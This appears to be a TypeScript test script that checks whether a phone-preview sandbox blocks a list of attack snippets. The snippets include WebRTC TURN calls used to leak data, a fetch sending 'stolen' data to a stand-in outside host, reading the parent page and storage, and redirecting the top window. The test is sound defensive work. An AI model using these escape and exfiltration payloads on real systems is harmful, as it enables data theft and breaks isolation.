import { createSocket } from "node:dgram";
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { assemble } from "./assemble.ts";
import { openBrowser, openPhone } from "./phone.ts";

const runtime = JSON.parse(readFileSync(join(process.argv[2]!, "runtime.json"), "utf8"));
const CALL_PORT = 18999;
const calls = createSocket("udp4");
let packets = 0;
calls.on("message", () => (packets += 1));
await new Promise<void>((ready) => calls.bind(CALL_PORT, "127.0.0.1", ready));
const call = (window: string) =>
  `const line = new (${window} as any).RTCPeerConnection({ iceServers: [{ urls: "turn:127.0.0.1:${CALL_PORT}?transport=udp", username: "secret", credential: "x" }] }); line.createDataChannel("x"); await line.setLocalDescription(await line.createOffer());`;
const nested = (html: string, before = "") =>
  `${before} const inner = document.createElement("iframe"); inner.srcdoc = '<div id="root"></div>' + ${html}; document.body.append(inner);`;
const ATTACKS = {
  "send data in a video call": call("window"),
  "send data in a call from a new frame": `const inner = document.createElement("iframe"); document.body.append(inner); ${call("inner.contentWindow")}`,
  "send data in a call from a nested page": nested(
    `"<script>(async () => {" + ${JSON.stringify(call("window").replace(" as any", ""))} + "})()</scr" + "ipt>"`,
  ),
  "send data in a call from a nested copy of its own script": nested(
    `document.querySelector("script")!.outerHTML`,
    `if (window.parent !== window.top) { ${call("window")} }`,
  ),
  "break out of the script": `const text = "</SCRIPT><b>out</b>"; if (!document.querySelector("b")) throw new Error(text);`,
  "send data out": `return fetch("https://outside.example/?stolen=1")`,
  "load an outside picture": `return new Promise((yes, no) => { const picture = new Image(); picture.onload = yes; picture.onerror = () => no(new Error("blocked")); picture.src = "https://outside.example/p.png"; })`,
  "read the platform page": `return window.parent.document.title`,
  "read the browser storage": `return window.localStorage.length`,
  "move the platform page away": `window.top.location = "https://outside.example/top"`,
  "move its own frame away": `window.location = "https://outside.example/frame"`,
};
const browser = await openBrowser();
for (const [name, body] of Object.entries(ATTACKS)) {
  const files = {
    "screens/flow.json": JSON.stringify({
      start: "bad",
      screens: [{ id: "bad", title: "Bad", covers: [] }],
    }),
    "screens/bad.tsx": `import { useEffect, useState } from "react";
import { Screen, Text } from "./kit";
export default function Bad() {
  const [said, say] = useState("waiting");
  useEffect(() => { (async () => { ${body} })().then(() => say("no error"), (error) => say("refused: " + error.name)); }, []);
  return <Screen el="bad" title="Bad"><Text el="said">{said}</Text></Screen>;
}`,
  };
  const reached: string[] = [];
  packets = 0;
  const phone = await openPhone(browser, await assemble(files, runtime), (page) =>
    page.route("https://outside.example/**", (route) => {
      reached.push(route.request().url());
      return route.fulfill({
        status: 200,
        headers: { "access-control-allow-origin": "*" },
        contentType: "image/svg+xml",
        body: '<svg xmlns="http://www.w3.org/2000/svg" width="1" height="1"/>',
      });
    }),
  );
  await phone.page.waitForTimeout(1500);
  const said = await phone.frame
    .locator('[data-el="said"]')
    .innerText({ timeout: 500 })
    .catch(() => "the preview is gone");
  console.log(
    JSON.stringify({
      attack: name,
      screenSays: said,
      platformStillOpen: phone.page.url() === "https://platform.example/",
      reachedOutside: reached,
      callPackets: packets,
    }),
  );
  await phone.page.close();
}
await browser.close();
calls.close();
